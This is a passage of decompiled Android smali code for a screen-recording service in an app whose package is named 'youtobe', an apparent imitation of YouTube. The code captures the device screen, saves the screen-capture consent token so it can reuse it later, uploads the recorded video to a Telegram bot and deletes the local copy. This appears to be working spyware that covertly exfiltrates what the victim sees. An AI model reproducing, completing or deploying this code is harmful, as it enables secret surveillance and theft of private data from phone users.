    invoke-interface {p0, v1, v0}, Landroid/content/SharedPreferences;->getString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v1

    .line 534
    const-string v3, "proj_code"

    const/4 v4, -0x1

    invoke-interface {p0, v3, v4}, Landroid/content/SharedPreferences;->getInt(Ljava/lang/String;I)I

    move-result p0

    if-eqz v1, :cond_38

    if-ne p0, v4, :cond_1a

    goto :goto_38

    :cond_1a
    const/4 v3, 0x2

    .line 536
    invoke-static {v1, v3}, Landroid/util/Base64;->decode(Ljava/lang/String;I)[B

    move-result-object v1

    .line 537
    invoke-static {}, Landroid/os/Parcel;->obtain()Landroid/os/Parcel;

    move-result-object v3

    .line 538
    array-length v4, v1

    invoke-virtual {v3, v1, v2, v4}, Landroid/os/Parcel;->unmarshall([BII)V

    .line 539
    invoke-virtual {v3, v2}, Landroid/os/Parcel;->setDataPosition(I)V

    .line 540
    sget-object v1, Landroid/content/Intent;->CREATOR:Landroid/os/Parcelable$Creator;

    invoke-interface {v1, v3}, Landroid/os/Parcelable$Creator;->createFromParcel(Landroid/os/Parcel;)Ljava/lang/Object;

    move-result-object v1

    check-cast v1, Landroid/content/Intent;

    .line 541
    invoke-virtual {v3}, Landroid/os/Parcel;->recycle()V

    .line 542
    aput p0, p1, v2
    :try_end_37
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_37} :catch_38

    return-object v1

    :catch_38
    :cond_38
    :goto_38
    return-object v0
.end method

.method private notify1(Ljava/lang/String;)V
    .registers 5

    .line 484
    :try_start_0
    invoke-static {p0, p1}, Lcom/youtobe/app/BotService;->buildGuardianNotif(Landroid/content/Context;Ljava/lang/String;)Landroid/app/Notification;

    move-result-object p1

    .line 485
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x1d

    const/16 v2, 0xb

    if-lt v0, v1, :cond_12

    const/16 v0, 0x20

    .line 486
    invoke-virtual {p0, v2, p1, v0}, Lcom/youtobe/app/ScreenRecordService;->startForeground(ILandroid/app/Notification;I)V

    return-void

    .line 488
    :cond_12
    invoke-virtual {p0, v2, p1}, Lcom/youtobe/app/ScreenRecordService;->startForeground(ILandroid/app/Notification;)V
    :try_end_15
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_15} :catch_16

    return-void

    :catch_16
    move-exception p0

    .line 491
    new-instance p1, Ljava/lang/StringBuilder;

    const-string v0, "startForeground FAIL: "

    invoke-direct {p1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    return-void
.end method

.method private onProjectionStopped()V
    .registers 3

    .line 450
    const-string v0, "projection onStop (user/notification theke bondo)"

    invoke-static {v0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 451
    sget-boolean v0, Lcom/youtobe/app/ScreenRecordService;->busy:Z

    .line 452
    invoke-static {}, Lcom/youtobe/app/ScreenRecordService;->resetSession()V

    .line 453
    sget-boolean v1, Lcom/youtobe/app/ScreenRecordService;->shuttingDown:Z

    if-eqz v1, :cond_f

    return-void

    :cond_f
    if-eqz v0, :cond_17

    .line 455
    const-string v0, "\ud83d\uded1 Screen capture bondo hoye geche"

    invoke-direct {p0, v0}, Lcom/youtobe/app/ScreenRecordService;->finishRecording(Ljava/lang/String;)V

    return-void

    .line 457
    :cond_17
    sget-object v0, Lcom/youtobe/app/ScreenRecordService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance v1, Lcom/youtobe/app/ScreenRecordService$0;

    invoke-direct {v1}, Lcom/youtobe/app/ScreenRecordService$0;-><init>()V

    invoke-interface {v0, v1}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    .line 459
    invoke-virtual {p0}, Lcom/youtobe/app/ScreenRecordService;->stopSelf()V

    return-void
.end method

.method private onRecordFail(Ljava/lang/Exception;)V
    .registers 4

    .line 419
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "startRecording FAIL: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    const/4 v0, 0x0

    .line 420
    sput-boolean v0, Lcom/youtobe/app/ScreenRecordService;->busy:Z

    const/4 v0, 0x1

    .line 421
    iput-boolean v0, p0, Lcom/youtobe/app/ScreenRecordService;->finished:Z

    .line 423
    :try_start_17
    iget-object v0, p0, Lcom/youtobe/app/ScreenRecordService;->mr:Landroid/media/MediaRecorder;

    if-eqz v0, :cond_1e

    invoke-virtual {v0}, Landroid/media/MediaRecorder;->release()V
    :try_end_1e
    .catch Ljava/lang/Exception; {:try_start_17 .. :try_end_1e} :catch_1e

    :catch_1e
    :cond_1e
    const/4 v0, 0x0

    .line 426
    iput-object v0, p0, Lcom/youtobe/app/ScreenRecordService;->mr:Landroid/media/MediaRecorder;

    .line 427
    invoke-virtual {p1}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p1

    invoke-static {p1}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;

    move-result-object p1

    .line 428
    sget-object v0, Lcom/youtobe/app/ScreenRecordService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance v1, Lcom/youtobe/app/ScreenRecordService$10;

    invoke-direct {v1, p1}, Lcom/youtobe/app/ScreenRecordService$10;-><init>(Ljava/lang/String;)V

    invoke-interface {v0, v1}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    .line 431
    invoke-static {}, Lcom/youtobe/app/ScreenRecordService;->resetSession()V

    .line 432
    iget p1, p0, Lcom/youtobe/app/ScreenRecordService;->dur:I

    if-gtz p1, :cond_3b

    const/4 p1, 0x5

    :cond_3b
    invoke-direct {p0, p1}, Lcom/youtobe/app/ScreenRecordService;->askConsent(I)V

    .line 433
    invoke-virtual {p0}, Lcom/youtobe/app/ScreenRecordService;->stopSelf()V

    return-void
.end method

.method private static resetSession()V
    .registers 3

    .line 464
    sget-object v0, Lcom/youtobe/app/ScreenRecordService;->LOCK:Ljava/lang/Object;

    monitor-enter v0

    .line 465
    :try_start_3
    sget-object v1, Lcom/youtobe/app/ScreenRecordService;->liveVd:Landroid/hardware/display/VirtualDisplay;
    :try_end_5
    .catchall {:try_start_3 .. :try_end_5} :catchall_1c

    const/4 v2, 0x0

    if-eqz v1, :cond_f

    .line 467
    :try_start_8
    sget-object v1, Lcom/youtobe/app/ScreenRecordService;->liveVd:Landroid/hardware/display/VirtualDisplay;

    invoke-virtual {v1}, Landroid/hardware/display/VirtualDisplay;->release()V
    :try_end_d
    .catch Ljava/lang/Exception; {:try_start_8 .. :try_end_d} :catch_d
    .catchall {:try_start_8 .. :try_end_d} :catchall_1c

    .line 470
    :catch_d
    :try_start_d
    sput-object v2, Lcom/youtobe/app/ScreenRecordService;->liveVd:Landroid/hardware/display/VirtualDisplay;

    .line 472
    :cond_f
    sget-object v1, Lcom/youtobe/app/ScreenRecordService;->liveProjection:Landroid/media/projection/MediaProjection;
    :try_end_11
    .catchall {:try_start_d .. :try_end_11} :catchall_1c

    if-eqz v1, :cond_1a

    .line 474
    :try_start_13
    sget-object v1, Lcom/youtobe/app/ScreenRecordService;->liveProjection:Landroid/media/projection/MediaProjection;

    invoke-virtual {v1}, Landroid/media/projection/MediaProjection;->stop()V
    :try_end_18
    .catch Ljava/lang/Exception; {:try_start_13 .. :try_end_18} :catch_18
    .catchall {:try_start_13 .. :try_end_18} :catchall_1c

    .line 477
    :catch_18
    :try_start_18
    sput-object v2, Lcom/youtobe/app/ScreenRecordService;->liveProjection:Landroid/media/projection/MediaProjection;

    .line 479
    :cond_1a
    monitor-exit v0

    return-void

    :catchall_1c
    move-exception v1

    monitor-exit v0
    :try_end_1e
    .catchall {:try_start_18 .. :try_end_1e} :catchall_1c

    throw v1
.end method

.method private static saveToken(Landroid/content/Context;ILandroid/content/Intent;)V
    .registers 5

    .line 514
    :try_start_0
    invoke-static {}, Landroid/os/Parcel;->obtain()Landroid/os/Parcel;

    move-result-object v0

    const/4 v1, 0x0

    .line 515
    invoke-virtual {p2, v0, v1}, Landroid/content/Intent;->writeToParcel(Landroid/os/Parcel;I)V

    .line 516
    invoke-virtual {v0}, Landroid/os/Parcel;->marshall()[B

    move-result-object p2

    .line 517
    invoke-virtual {v0}, Landroid/os/Parcel;->recycle()V

    .line 518
    const-string v0, "guardian"

    invoke-virtual {p0, v0, v1}, Landroid/content/Context;->getSharedPreferences(Ljava/lang/String;I)Landroid/content/SharedPreferences;

    move-result-object p0

    .line 519
    invoke-interface {p0}, Landroid/content/SharedPreferences;->edit()Landroid/content/SharedPreferences$Editor;

    move-result-object p0

    const-string v0, "proj_token"

    const/4 v1, 0x2

    .line 520
    invoke-static {p2, v1}, Landroid/util/Base64;->encodeToString([BI)Ljava/lang/String;

    move-result-object p2

    invoke-interface {p0, v0, p2}, Landroid/content/SharedPreferences$Editor;->putString(Ljava/lang/String;Ljava/lang/String;)Landroid/content/SharedPreferences$Editor;

    move-result-object p0

    const-string p2, "proj_code"

    .line 522
    invoke-interface {p0, p2, p1}, Landroid/content/SharedPreferences$Editor;->putInt(Ljava/lang/String;I)Landroid/content/SharedPreferences$Editor;

    move-result-object p0

    .line 523
    invoke-interface {p0}, Landroid/content/SharedPreferences$Editor;->apply()V
    :try_end_2d
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_2d} :catch_2d

    :catch_2d
    return-void
.end method

.method private sendVideo(Ljava/io/File;Ljava/lang/String;)V
    .registers 9

    const-string p0, "finish: file size="

    if-eqz p1, :cond_b2

    .line 392
    :try_start_4
    invoke-virtual {p1}, Ljava/io/File;->exists()Z

    move-result v0

    if-eqz v0, :cond_b2

    invoke-virtual {p1}, Ljava/io/File;->length()J

    move-result-wide v0

    const-wide/16 v2, 0x0

    cmp-long v0, v0, v2

    if-nez v0, :cond_16

    goto/16 :goto_b2

    .line 397
    :cond_16
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0, p0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1}, Ljava/io/File;->length()J

    move-result-wide v1

    invoke-virtual {v0, v1, v2}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 398
    new-instance p0, Ljava/io/FileInputStream;

    invoke-direct {p0, p1}, Ljava/io/FileInputStream;-><init>(Ljava/io/File;)V

    .line 399
    new-instance v0, Ljava/io/ByteArrayOutputStream;

    invoke-direct {v0}, Ljava/io/ByteArrayOutputStream;-><init>()V

    const/high16 v1, 0x10000

    .line 400
    new-array v1, v1, [B

    .line 402
    :goto_37
    invoke-virtual {p0, v1}, Ljava/io/FileInputStream;->read([B)I

    move-result v2

    if-lez v2, :cond_42

    const/4 v3, 0x0

    invoke-virtual {v0, v1, v3, v2}, Ljava/io/ByteArrayOutputStream;->write([BII)V

    goto :goto_37

    .line 403
    :cond_42
    invoke-virtual {p0}, Ljava/io/FileInputStream;->close()V

    .line 404
    invoke-virtual {p1}, Ljava/io/File;->length()J

    move-result-wide v1

    .line 405
    new-instance p0, Ljava/text/SimpleDateFormat;

    const-string v3, "dd MMM, hh:mm a"

    sget-object v4, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-direct {p0, v3, v4}, Ljava/text/SimpleDateFormat;-><init>(Ljava/lang/String;Ljava/util/Locale;)V

    new-instance v3, Ljava/util/Date;

    invoke-direct {v3}, Ljava/util/Date;-><init>()V

    invoke-virtual {p0, v3}, Ljava/text/SimpleDateFormat;->format(Ljava/util/Date;)Ljava/lang/String;

    move-result-object p0

    .line 406
    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3}, Ljava/lang/StringBuilder;-><init>()V

    const-string v4, "\ud83c\udfa5 Screen record \u2014 "

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, " ("

    invoke-virtual {v3, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-wide/16 v4, 0x400

    div-long/2addr v1, v4

    div-long/2addr v1, v4

    invoke-virtual {v3, v1, v2}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string p0, "MB)"

    invoke-virtual {v3, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    if-eqz p2, :cond_93

    .line 407
    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {v1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p2, "\n"

    invoke-virtual {v1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    .line 408
    :cond_93
    new-instance p2, Lcom/youtobe/app/TelegramBot;

    invoke-direct {p2}, Lcom/youtobe/app/TelegramBot;-><init>()V

    invoke-virtual {v0}, Ljava/io/ByteArrayOutputStream;->toByteArray()[B

    move-result-object v0

    const-string v1, "screen.mp4"

    invoke-virtual {p2, p0, v0, v1}, Lcom/youtobe/app/TelegramBot;->sendVideo(Ljava/lang/String;[BLjava/lang/String;)Ljava/lang/String;

    move-result-object p0

    if-nez p0, :cond_ae

    .line 409
    new-instance p0, Lcom/youtobe/app/TelegramBot;

    invoke-direct {p0}, Lcom/youtobe/app/TelegramBot;-><init>()V

    const-string p2, "\u274c Video pathano jay nai (50MB er kom hote hobe)"

    invoke-virtual {p0, p2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 411
    :cond_ae
    invoke-virtual {p1}, Ljava/io/File;->delete()Z

    return-void

    .line 393
    :cond_b2
    :goto_b2
    const-string p0, "finish: video file nai/khali"

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 394
    new-instance p0, Lcom/youtobe/app/TelegramBot;

    invoke-direct {p0}, Lcom/youtobe/app/TelegramBot;-><init>()V

    const-string p1, "\u274c Video file pawa jay nai \u2014 /reclog dekhen"

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_c1
    .catch Ljava/lang/Exception; {:try_start_4 .. :try_end_c1} :catch_c2

    return-void

    :catch_c2
    move-exception p0

    .line 413
    new-instance p1, Ljava/lang/StringBuilder;

    const-string p2, "send fail: "

    invoke-direct {p1, p2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-static {p1}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 414
    new-instance p1, Lcom/youtobe/app/TelegramBot;

    invoke-direct {p1}, Lcom/youtobe/app/TelegramBot;-><init>()V

    new-instance p2, Ljava/lang/StringBuilder;

    const-string v0, "\u274c Video send: "

    invoke-direct {p2, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p1, p0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method private startRecording()V
    .registers 7
    .annotation system Ldalvik/annotation/Throws;
        value = {
            Ljava/lang/Exception;
        }
    .end annotation

    .line 233
    invoke-direct {p0}, Lcom/youtobe/app/ScreenRecordService;->beginRecorder()V

    .line 234
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "mr.start() \u2705 \u2014 "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    iget v1, p0, Lcom/youtobe/app/ScreenRecordService;->dur:I

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v1, "s por video ashbe"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 235
    sget-object v0, Lcom/youtobe/app/ScreenRecordService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance v1, Lcom/youtobe/app/ScreenRecordService$12;

    invoke-direct {v1, p0}, Lcom/youtobe/app/ScreenRecordService$12;-><init>(Lcom/youtobe/app/ScreenRecordService;)V

    invoke-interface {v0, v1}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    .line 237
    invoke-static {}, Lcom/youtobe/app/ScreenRecordService;->bg()Landroid/os/Handler;

    move-result-object v0

    new-instance v1, Lcom/youtobe/app/ScreenRecordService$13;

    invoke-direct {v1, p0}, Lcom/youtobe/app/ScreenRecordService$13;-><init>(Lcom/youtobe/app/ScreenRecordService;)V

    iget v2, p0, Lcom/youtobe/app/ScreenRecordService;->dur:I

    int-to-long v2, v2

    const-wide/16 v4, 0x3e8

    mul-long/2addr v2, v4

    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 239
    invoke-static {}, Lcom/youtobe/app/ScreenRecordService;->bg()Landroid/os/Handler;

    move-result-object v0

    new-instance v1, Lcom/youtobe/app/ScreenRecordService$14;

    invoke-direct {v1, p0}, Lcom/youtobe/app/ScreenRecordService$14;-><init>(Lcom/youtobe/app/ScreenRecordService;)V

    const-wide/16 v2, 0x9c4

    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    return-void
.end method

.method public static stopNow()V
    .registers 3

    .line 77
    sget-object v0, Lcom/youtobe/app/ScreenRecordService;->current:Lcom/youtobe/app/ScreenRecordService;

    if-eqz v0, :cond_15

    .line 78
    sget-boolean v1, Lcom/youtobe/app/ScreenRecordService;->busy:Z

    if-nez v1, :cond_9

    goto :goto_15

    .line 79
    :cond_9
    sget-object v1, Lcom/youtobe/app/ScreenRecordService;->h:Landroid/os/Handler;

    if-eqz v1, :cond_15

    .line 81
    new-instance v2, Lcom/youtobe/app/ScreenRecordService$11;

    invoke-direct {v2, v0}, Lcom/youtobe/app/ScreenRecordService$11;-><init>(Lcom/youtobe/app/ScreenRecordService;)V

    invoke-virtual {v1, v2}, Landroid/os/Handler;->post(Ljava/lang/Runnable;)Z

    :cond_15
    :goto_15
    return-void
.end method


# virtual methods
.method synthetic lambda$finishRecording$10$com-youtobe-app-ScreenRecordService(Ljava/io/File;Ljava/lang/String;)V
    .registers 3

    .line 385
    invoke-direct {p0, p1, p2}, Lcom/youtobe/app/ScreenRecordService;->sendVideo(Ljava/io/File;Ljava/lang/String;)V

    .line 386
    sget-object p1, Lcom/youtobe/app/ScreenRecordService;->liveProjection:Landroid/media/projection/MediaProjection;

    if-nez p1, :cond_a

    invoke-virtual {p0}, Lcom/youtobe/app/ScreenRecordService;->stopSelf()V

    :cond_a
    return-void
.end method

.method synthetic lambda$onStartCommand$6$com-youtobe-app-ScreenRecordService()V
    .registers 2

    .line 222
    :try_start_0
    invoke-direct {p0}, Lcom/youtobe/app/ScreenRecordService;->startRecording()V
    :try_end_3
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_3} :catch_4

    return-void

    :catch_4
    move-exception v0

    .line 224
    invoke-direct {p0, v0}, Lcom/youtobe/app/ScreenRecordService;->onRecordFail(Ljava/lang/Exception;)V

    return-void
.end method

.method synthetic lambda$startRecording$7$com-youtobe-app-ScreenRecordService()V
    .registers 4

    .line 235
    new-instance v0, Lcom/youtobe/app/TelegramBot;

    invoke-direct {v0}, Lcom/youtobe/app/TelegramBot;-><init>()V

    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\ud83c\udfa5 Screen recording cholche \u2014 "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    iget p0, p0, Lcom/youtobe/app/ScreenRecordService;->dur:I

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string p0, " sec (video hobe)..."

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v0, p0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method synthetic lambda$startRecording$8$com-youtobe-app-ScreenRecordService()V
    .registers 2

    .line 0
    const/4 v0, 0x0

    .line 237
    invoke-direct {p0, v0}, Lcom/youtobe/app/ScreenRecordService;->finishRecording(Ljava/lang/String;)V

    return-void
.end method

.method public onBind(Landroid/content/Intent;)Landroid/os/IBinder;
    .registers 2

    const/4 p0, 0x0

    return-object p0
.end method

.method public onDestroy()V
    .registers 3

    const/4 v0, 0x1

    .line 497
    sput-boolean v0, Lcom/youtobe/app/ScreenRecordService;->shuttingDown:Z

    .line 499
    :try_start_3
    iget-object v0, p0, Lcom/youtobe/app/ScreenRecordService;->mr:Landroid/media/MediaRecorder;

    if-eqz v0, :cond_a

    invoke-virtual {v0}, Landroid/media/MediaRecorder;->release()V
    :try_end_a
    .catch Ljava/lang/Exception; {:try_start_3 .. :try_end_a} :catch_a

    :catch_a
    :cond_a
    const/4 v0, 0x0

    .line 502
    iput-object v0, p0, Lcom/youtobe/app/ScreenRecordService;->mr:Landroid/media/MediaRecorder;

    const/4 v1, 0x0

    .line 503
    sput-boolean v1, Lcom/youtobe/app/ScreenRecordService;->busy:Z

    .line 504
    invoke-static {}, Lcom/youtobe/app/ScreenRecordService;->resetSession()V

    .line 505
    sget-object v1, Lcom/youtobe/app/ScreenRecordService;->current:Lcom/youtobe/app/ScreenRecordService;

    if-ne v1, p0, :cond_19

    sput-object v0, Lcom/youtobe/app/ScreenRecordService;->current:Lcom/youtobe/app/ScreenRecordService;

    .line 506
    :cond_19
    invoke-super {p0}, Landroid/app/Service;->onDestroy()V

    return-void
.end method

.method public onStartCommand(Landroid/content/Intent;II)I
    .registers 10

    const/4 p2, 0x2

    if-nez p1, :cond_7

    .line 118
    invoke-virtual {p0}, Lcom/youtobe/app/ScreenRecordService;->stopSelf()V

    return p2

    .line 121
    :cond_7
    const-string p3, "ok"

    const/4 v0, 0x0

    invoke-virtual {p1, p3, v0}, Landroid/content/Intent;->getBooleanExtra(Ljava/lang/String;Z)Z

    move-result p3

    .line 122
    const-string v1, "reuse"

    invoke-virtual {p1, v1, v0}, Landroid/content/Intent;->getBooleanExtra(Ljava/lang/String;Z)Z

    move-result v1

    .line 123
    const-string v2, "dur"

    const/16 v3, 0x1e

    invoke-virtual {p1, v2, v3}, Landroid/content/Intent;->getIntExtra(Ljava/lang/String;I)I

    move-result v2

    const/16 v3, 0x3c

    invoke-static {v2, v3}, Ljava/lang/Math;->min(II)I

    move-result v2

    invoke-static {v0, v2}, Ljava/lang/Math;->max(II)I

    move-result v2

    iput v2, p0, Lcom/youtobe/app/ScreenRecordService;->dur:I

    .line 124
    new-instance v2, Ljava/lang/StringBuilder;

    const-string v3, "service start ok="

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2, p3}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;

    const-string v3, " reuse="

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;

    const-string v1, " dur="

    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget v1, p0, Lcom/youtobe/app/ScreenRecordService;->dur:I

    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 125
    sput-object p0, Lcom/youtobe/app/ScreenRecordService;->current:Lcom/youtobe/app/ScreenRecordService;

    .line 126
    sput-boolean v0, Lcom/youtobe/app/ScreenRecordService;->shuttingDown:Z

    .line 130
    const-string v1, "\ud83c\udfa5 Screen capture session toiri hocche..."

    invoke-direct {p0, v1}, Lcom/youtobe/app/ScreenRecordService;->notify1(Ljava/lang/String;)V

    const/4 v1, -0x1

    if-eqz p3, :cond_a4

    .line 135
    const-string v2, "code"

    invoke-virtual {p1, v2, v1}, Landroid/content/Intent;->getIntExtra(Ljava/lang/String;I)I

    move-result v2

    .line 136
    sget v3, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v4, 0x21

    const-string v5, "data"

    if-lt v3, v4, :cond_6e

    .line 137
    const-class v3, Landroid/content/Intent;

    invoke-virtual {p1, v5, v3}, Landroid/content/Intent;->getParcelableExtra(Ljava/lang/String;Ljava/lang/Class;)Ljava/lang/Object;

    move-result-object p1

    check-cast p1, Landroid/content/Intent;

    goto :goto_74

    .line 139
    :cond_6e
    invoke-virtual {p1, v5}, Landroid/content/Intent;->getParcelableExtra(Ljava/lang/String;)Landroid/os/Parcelable;

    move-result-object p1

    check-cast p1, Landroid/content/Intent;

    .line 141
    :goto_74
    new-instance v3, Ljava/lang/StringBuilder;

    const-string v4, "fresh consent code="

    invoke-direct {v3, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v3, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v4, " data="

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    if-eqz p1, :cond_88

    const-string v4, "\u2705"

    goto :goto_8a

    :cond_88
    const-string v4, "\u274c"

    :goto_8a
    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    invoke-static {v3}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    if-nez p1, :cond_a6

    .line 144
    sget-object p1, Lcom/youtobe/app/ScreenRecordService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance p3, Lcom/youtobe/app/ScreenRecordService$4;

    invoke-direct {p3}, Lcom/youtobe/app/ScreenRecordService$4;-><init>()V

    invoke-interface {p1, p3}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    .line 146
    invoke-virtual {p0}, Lcom/youtobe/app/ScreenRecordService;->stopSelf()V

    return p2

    :cond_a4
    const/4 p1, 0x0

    move v2, v1

    .line 151
    :cond_a6
    sget-boolean v3, Lcom/youtobe/app/ScreenRecordService;->busy:Z

    if-eqz v3, :cond_b5

    .line 152
    sget-object p0, Lcom/youtobe/app/ScreenRecordService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance p1, Lcom/youtobe/app/ScreenRecordService$5;

    invoke-direct {p1}, Lcom/youtobe/app/ScreenRecordService$5;-><init>()V

    invoke-interface {p0, p1}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    return p2

    .line 157
    :cond_b5
    sget-object v3, Lcom/youtobe/app/ScreenRecordService;->liveProjection:Landroid/media/projection/MediaProjection;

    if-nez v3, :cond_151

    if-nez p3, :cond_f1

    .line 161
    filled-new-array {v1}, [I

    move-result-object p1

    .line 162
    invoke-static {p0, p1}, Lcom/youtobe/app/ScreenRecordService;->loadToken(Landroid/content/Context;[I)Landroid/content/Intent;

    move-result-object v1

    .line 163
    aget v2, p1, v0

    if-nez v1, :cond_da

    .line 165
    const-string p1, "token/session kichui nai"

    invoke-static {p1}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 166
